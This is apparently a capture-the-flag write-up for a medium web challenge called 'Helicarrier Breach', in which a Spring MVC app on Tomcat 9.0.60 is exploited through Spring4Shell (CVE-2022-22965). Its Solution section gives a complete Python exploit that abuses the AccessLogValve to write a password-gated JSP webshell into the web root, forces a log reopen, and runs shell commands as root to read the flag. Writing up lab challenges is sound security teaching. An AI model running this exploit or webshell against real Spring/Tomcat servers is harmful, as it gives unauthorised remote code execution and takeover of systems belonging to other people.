---
title: "Helicarrier Breach"
ctf: "BitCTF"
date: 2026-06-21
category: web
difficulty: medium
points: 200
flag_format: "bitctf{{...}}"
author: "sakib"
---

# Helicarrier Breach

## Summary

A Spring MVC registry app on **Apache Tomcat 9.0.60** is vulnerable to **Spring4Shell
(CVE-2022-22965)**. Spring data-binding reaches `class.module.classLoader.resources.
context.parent.pipeline.first` — the Host pipeline's **AccessLogValve** — letting us
rewrite the access-log pattern/path to drop a JSP webshell into the served webapp root
and get RCE as root. The flag is an environment variable (`FLAG=...`).

## Solution

### Step 1: Confirm the binding + valve

`/search` reflects `name/rank/division`. Binding `...pipeline.first.{rotatable,enabled}=x`
→ HTTP 400 (boolean coercion on the live object) ⇒ `.first` is an `AccessLogValve`.
docBase is standard: `/usr/local/tomcat/webapps/ROOT` (served at `/`).

### Step 2: Write a clean JSP via the access log, force a reopen, exec

Three gotchas that matter:
1. Put the JSP **code in the `pattern`** (written literally), and supply only the tokens
   `<%` / `Runtime` / `%>//` via headers `c2`/`c1`/`suffix` — header *values* get
   **escaped** by the valve, so quotes in a header break compilation.
2. Send those headers on **every** logged request (setup + triggers), else `%{..}i` → `-`.
3. Changing only `prefix` doesn't reopen the log file. Set **`fileDateFormat` to a quoted
   literal** (e.g. `'z9'`) to change the date-stamp → forces a rotation/reopen with a
   fresh, predictable filename (`<prefix>z9.jsp`) containing only clean JSP lines.
   Also `buffered=false` so it flushes immediately.

```python
import urllib.request, urllib.parse, time, ssl
B="http://<host>"; ctx=ssl._create_unverified_context()
P="class.module.classLoader.resources.context.parent.pipeline.first."
PREFIX,STAMP="dossier","z9"; FNAME=f"{PREFIX}{STAMP}.jsp"
pattern=('%{c2}i if("j".equals(request.getParameter("pwd"))){ java.io.InputStream in = '
 '%{c1}i.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("cmd")}).getInputStream(); '
 'int a=-1; byte[] bb=new byte[4096]; while((a=in.read(bb))!=-1){ out.println(new String(bb,0,a)); } } %{suffix}i')
H={"Content-Type":"application/x-www-form-urlencoded","c1":"Runtime","c2":"<%","suffix":"%>//"}
def req(p,d=None,h=None,m=None):
    r=urllib.request.Request(B+p,data=(d.encode() if d else None),headers=h or {},method=m)
    try: import urllib.error;  return urllib.request.urlopen(r,timeout=25,context=ctx).read()
    except Exception as e: return getattr(e,'read',lambda:b'')()
body="&".join(f"{urllib.parse.quote(k,safe='')}={urllib.parse.quote(v,safe='')}" for k,v in [
 ("name","a"),("rank","b"),("division","c"),(P+"pattern",pattern),(P+"suffix",".jsp"),
 (P+"directory","webapps/ROOT"),(P+"prefix",PREFIX),(P+"fileDateFormat","'%s'"%STAMP),(P+"buffered","false")])
req("/search",body,H,"POST"); time.sleep(2.2)
for _ in range(4): req("/search","name=x&rank=y&division=z",H,"POST"); time.sleep(0.4)
time.sleep(1.2)
print(req(f"/{FNAME}?pwd=j&cmd=env").decode("latin1"))   # FLAG=... in env
```

### Step 3: Read the flag

`uid=0(root)`. `env` →

```
FLAG=bitctf{{sp4_sh3ll_h3l1carr13r_0wn3d}}
```

## Flag

```
bitctf{{sp4_sh3ll_h3l1carr13r_0wn3d}}
```
